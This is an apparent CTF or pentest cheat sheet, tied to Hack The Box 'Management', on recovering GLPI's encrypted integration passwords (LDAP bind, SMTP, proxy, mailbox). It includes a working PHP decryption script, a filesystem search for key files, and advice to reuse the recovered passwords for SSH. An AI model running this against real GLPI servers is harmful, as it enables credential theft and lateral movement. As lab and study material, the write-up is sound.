# GLPI — decrypt stored secrets (LDAP bind, SMTP, proxy, mail collectors)

GLPI encrypts integration passwords (not user logins — those are bcrypt) with a key file and libsodium. If you can read the GLPI code/key on disk **and** the DB (or a DB dump), you can recover these in cleartext. They are prime **password-reuse** candidates for SSH/other accounts.

## Where the secrets live (DB)
| Table / column | Secret |
|---|---|
| `glpi_authldaps.rootdn_passwd` | LDAP bind (e.g. `svc-glpi`) — **often reused for a system user** |
| `glpi_mailcollectors.passwd` | IMAP/POP mailbox password |
| `glpi_configs` name=`smtp_passwd` / `proxy_passwd` | SMTP / proxy creds |

## The key
- New scheme (GLPI 10+): libsodium. Key file `glpicrypt.key` = **raw 32 bytes**.
- Config dir varies: `/etc/glpi`, `/opt/glpi/config`, `/var/lib/glpi/config`, `/opt/glpi/files/_config`. Find it: `find / -name glpicrypt.key -o -name glpi.key 2>/dev/null`.
- Algorithm: `sodium_crypto_aead_xchacha20poly1305_ietf`. Stored value = `base64( nonce[24] . ciphertext+tag[16] )`, empty AD.
- Legacy scheme (old GLPI): `glpi.key` + a per-char subtract cipher (`GLPIKey::decryptUsingLegacyKey`).

## ✅ Decrypt ON THE BOX (the reliable way)
Use GLPI's own `GLPIKey`, or raw sodium against the **real key file + live DB value**. Never retype the base64 key/ciphertext into a terminal — one flipped char or a trailing newline = auth-tag failure that looks like a "wrong/rotated key."

```php
<?php
error_reporting(0);
$m = new mysqli('127.0.0.1','glpi','<DBPASS>','glpidb');
$ciphers = [];
foreach ($m->query("SELECT rootdn,rootdn_passwd FROM glpi_authldaps") as $r)
  if ($r['rootdn_passwd']) $ciphers[$r['rootdn']] = $r['rootdn_passwd'];

// 1) GLPI's own class (what "built-in functionality" means)
foreach (['/etc/glpi','/opt/glpi/config','/opt/glpi/files/_config','/var/lib/glpi/config'] as $cd) {
  if (!is_file("$cd/glpicrypt.key")) continue;
  if (!defined('GLPI_CONFIG_DIR')) define('GLPI_CONFIG_DIR', $cd);
  @require_once '/opt/glpi/vendor/autoload.php';
  @require_once '/opt/glpi/src/GLPIKey.php';
  if (class_exists('GLPIKey')) {
    $k = new GLPIKey();
    foreach ($ciphers as $dn=>$c) echo "[GLPIKey $cd] $dn => ".var_export($k->decrypt($c),true)."\n";
    break;
  }
}

// 2) fallback: brute every key file x {secretbox, aead-ietf}
$keys = [];
foreach (explode("\n", shell_exec('find / \( -name glpicrypt.key -o -name glpi.key \) 2>/dev/null')) as $f) {
  $f = trim($f); if ($f==='' || !is_file($f)) continue; $keys[$f] = file_get_contents($f);
}
foreach ($ciphers as $dn=>$c) {
  $b = base64_decode($c);
  foreach ($keys as $f=>$kv) foreach ([$kv, rtrim($kv,"\r\n"), substr($kv,0,32)] as $k) {
    if (strlen($k)!=32) continue;
    $n = substr($b,0,24); $ct = substr($b,24);
    $a = @sodium_crypto_secretbox_open($ct,$n,$k);                                  if ($a!==false) echo "[secretbox $f] $dn => $a\n";
    $d = @sodium_crypto_aead_xchacha20poly1305_ietf_decrypt($ct,'',$n,$k);          if ($d!==false && $d!==null) echo "[aead $f] $dn => $d\n";
  }
}
```
Run: `php /tmp/d.php` (or `php8.3`). Transfer via a **quoted heredoc** (`cat > /tmp/d.php <<'EOF' … EOF`) or file upload — not base64 hand-pasted.

## Python equivalent (off-box, if you have exact key+value as bytes)
XChaCha20-Poly1305-IETF = HChaCha20 subkey from `nonce[:16]`, then ChaCha20Poly1305-IETF with nonce `\x00\x00\x00\x00 + nonce[16:24]`. pynacl: `nacl.bindings.crypto_aead_xchacha20poly1305_ietf_decrypt(ct, b'', nonce, key)`.

## Lesson
A libsodium decrypt returning false / `InvalidTag` has **two** causes: wrong key **or corrupted input**. Check input corruption first (retyped base64, key-file newline, wrong config dir) by reproducing on the box with the native key file — *before* concluding the key is rotated. On HTB Management this mistake cost hours; the `svc-glpi` password (`rootdn_passwd`) was reused verbatim for SSH user `owen`.
